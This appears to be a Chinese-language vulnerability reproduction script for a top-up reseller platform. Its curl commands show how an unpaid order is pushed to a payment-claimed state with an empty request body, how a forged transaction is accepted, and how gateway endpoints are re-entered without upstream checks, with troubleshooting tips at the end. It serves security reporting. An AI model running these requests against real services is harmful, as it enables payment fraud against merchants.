# 代充平台（多品牌站，api.<平台域>）POST /api/orders/{orderNo}/paid-claim
# 空 body {} + 自有订单查询令牌 → 未付款订单 pending_payment → pending_confirm，写入 paidClaimedAt
# 服务端不校验 tradeNo / out_trade_no / amount / sign / channel，也不向上游回查
#
# ── 前置条件 ────────────────────────────────────────────────────────────────
#   · 零账号 / 零 Cookie / 零 Authorization；只需一张自己创建的未支付订单
#   · 需要两样东西（下单响应直接返回）：
#       data.order.orderNo      —— 订单号
#       data.order.lookupToken  —— 12 位 hex 的 X-Order-Lookup-Token
#   · 下单前先从 GET /api/content/site?host=<SITE> 取 X-Site-Assertion
#     该断言是 Host 声明型 HMAC（约 600s 有效，不绑会话/客户端），前端注入 X-Site-Host / X-Site-Assertion
#   · curl 必须 --noproxy '*' 直连（走平台代理会改写响应体 = 假阴性）；串行 ≥3s（有 429 TOO_MANY_REQUESTS 频控）
#
# ── 0) 建单：拿 orderNo + lookupToken ───────────────────────────────────────
API='https://api.<平台域>'; SITE='<品牌站 host>'; J='Content-Type: application/json'
ASSERT=$(curl -sS --noproxy '*' "$API/api/content/site?host=$SITE" | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["siteAssertion"])')
curl -sS --noproxy '*' -D create.hdr -o create.json -X POST "$API/api/orders" \
  -H "$J" -H "X-Site-Host: $SITE" -H "X-Site-Assertion: $ASSERT" \
  -H "Origin: https://$SITE" -H "Referer: https://$SITE/buy" \
  --data '{"email":"<自有邮箱>","password":"<自有密码>","sku":"<SKU>","listingId":"<LIST-xxxxxx>","quantity":1,"source":"<SITE>-web/<LIST-xxxxxx>","device":"pc","locale":"zh-CN","idempotencyKey":"<uuid>","urgent":false,"invoiceRequested":false}'
python3 -c 'import json;o=json.load(open("create.json"))["data"]["order"];print(o["orderNo"],o["lookupToken"],o["status"])'
# 判据：201，status=pending_payment，lookupToken 为 12 位 hex
ORDER=<orderNo>; TOKEN=<lookupToken>

# ── 1) 生成收款信息（关键：只是生成收款码/收银台链接，不发生任何真实支付）──
#  分支 A：个人收款码
curl -sS --noproxy '*' -o fi.json -X POST "$API/api/orders/$ORDER/fiat-intent" \
  -H "$J" -H "X-Site-Host: $SITE" -H "X-Site-Assertion: $ASSERT" -H "X-Order-Lookup-Token: $TOKEN" \
  --data '{"method":"alipay_qr"}'
#   判据：200；data.order.paymentChannel=alipay_personal；paymentCodeImage 为 /api/content/pay-qr?... ；status 仍 pending_payment
#  分支 B：第三方网关（quick）
#  curl ... --data '{"method":"alipay_quick"}'
#   判据：200；paymentProvider=third_party；gatewayChannel=alipay；paymentAmount 含服务费（如 ¥110.64 = ¥109 + 150bps 的 ¥1.64）；
#        gatewayPayUrl=https://fe.<第三方域>/pay/submit/<20 位时间戳串>/

# ── 2) 主判据：空 body 推进状态 ────────────────────────────────────────────
curl -sS --noproxy '*' -D claim.hdr -o claim.json -X POST "$API/api/orders/$ORDER/paid-claim" \
  -H "$J" -H "X-Site-Host: $SITE" -H "X-Site-Assertion: $ASSERT" -H "X-Order-Lookup-Token: $TOKEN" \
  --data '{}'
python3 -c 'import json;o=json.load(open("claim.json"))["data"]["order"];print(o["status"],o.get("statusTime"),o.get("paidClaimedAt"),o.get("redeemCode"),o.get("fulfillment"))'
# 命中：HTTP 200 {"success":true,...}，
#   status: pending_payment → pending_confirm
#   statusTime == paidClaimedAt == 服务器当前时间（秒级）
#   请求体为空对象，无 tradeNo / out_trade_no / amount / sign / channel，仍被接受

# ── 3) 访问控制阴性对照（证明漏洞不在鉴权层，别误报成 BOLA）─────────────────
curl -sS --noproxy '*' -X POST "$API/api/orders/$ORDER/paid-claim" -H "$J" -H "X-Site-Host: $SITE" -H "X-Site-Assertion: $ASSERT" --data '{}'
curl -sS --noproxy '*' -X POST "$API/api/orders/$ORDER/paid-claim" -H "$J" -H "X-Site-Host: $SITE" -H "X-Site-Assertion: $ASSERT" -H 'X-Order-Lookup-Token: deadbeef0123' --data '{}'
# 判据：两条均为 401 {"code":"ORDER_TOKEN_REQUIRED","message":"请使用包含查询令牌的链接操作，或联系客服。"}
#      且回查 status 仍为 pending_payment —— token 校验点真实存在且不可绕过
# 伪造流水对照：body={"channel":"alipay_qr","tradeNo":"2026111122001400000000000001","out_trade_no":"<ORDER>","amount":"109.00","sign":"fake"} → 仍 200，状态/statusTime 不变（字段被整体忽略，幂等）

# ── 4) 交付侧判据（决定定级，必须做）──────────────────────────────────────
curl -sS --noproxy '*' "$API/api/orders/$ORDER?lite=1" -H "X-Site-Host: $SITE" -H "X-Site-Assertion: $ASSERT" -H "X-Order-Lookup-Token: $TOKEN"
curl -sS --noproxy '*' -X POST "$API/api/orders/$ORDER/deliveries/reveal"   -H "$J" -H "X-Site-Host: $SITE" -H "X-Site-Assertion: $ASSERT" -H "X-Order-Lookup-Token: $TOKEN" --data '{}'
curl -sS --noproxy '*' -X POST "$API/api/prepaid-cards/reveal" -H "$J" -H "X-Site-Host: $SITE" -H "X-Site-Assertion: $ASSERT" -H "X-Order-Lookup-Token: $TOKEN" --data '{}'
# 本例判据：t+0/30/90s fulfillment 恒为 route=manual|manual_fallback、status=manual_pending|awaiting_payment、deliveryAvailable=false、
#           redeemCode 为空；两个 reveal 均 404 {"code":"CONTENT_NOT_FOUND","message":"该订单暂无可领取的交付内容。"}
#           ⇒ 只推进申报态、未取到交付物；不要按 critical 报
#
# ── 5) quick 分支的三个旁证（说明该分支整条到账校验都不存在）────────────────
#   a) gateway-pay 可重入：同一订单重复 POST /api/orders/{ORDER}/gateway-pay {"channel":"alipay"} → 每次 200，状态不变
#   b) gateway-sync 无上游回查：POST /api/orders/{ORDER}/gateway-sync {} → 200，状态不变（未向第三方查单）
#   c) payment-reselect 可无限重建上游网单号：每次调用返回新的 gatewayPayUrl（.../pay/submit/<新时间戳串>/），
#      意味着可无限刷新上游收银台链接，与已/未支付无关联
#
# ── 6) 交付契约不一致（同站点，配置类缺陷，可与上条一起报）──────────────────
curl -sS --noproxy '*' "$API/api/products/listed" -H "X-Site-Host: $SITE" -H "X-Site-Assertion: $ASSERT"
# 判据：商品 extra.delivery="account"（宣称成品号/独享账号），但建单后订单 deliveryType="recharge"、
#      fulfillment.deliveryKind="code"、route="manual"、status="manual_pending"，全量 GET 无任何 account/credential 字段
#      ⇒ 对外承诺交付成品账号，后端按充值/兑换码模型履约；这也解释了为何推进后 deliveries/reveal 恒 404
#
# ── 失败时的常见原因 ────────────────────────────────────────────────────────
#   · 400 INVALID_INPUT「下单设备信息缺失，请刷新页面后重试」→ 建单 body 缺 device:"pc"|"h5"，与验证码无关
#   · 401 ORDER_TOKEN_REQUIRED → 缺 X-Order-Lookup-Token 或值错；这是访问控制正常工作，不是漏洞失败
#   · 400 INVALID_INPUT「请先选择人民币付款并获取收款信息」→ 未先调 fiat-intent 就走 paid-claim
#   · 429 TOO_MANY_REQUESTS → 请求过密，拉长到 ≥3–6s
#   · 401/403 且断言过期提示 → X-Site-Assertion 超过 ~600s，重新 GET /api/content/site 取新断言
#   · HTTP 000 / 响应体被截断 → 走了本机代理，改 --noproxy '*' 直连
#   · 推进成功但状态不变 → 该订单已在 pending_confirm 及之后（操作有状态机前置），换新单重跑
# ────────────────────────────────────────────────────────────────────────────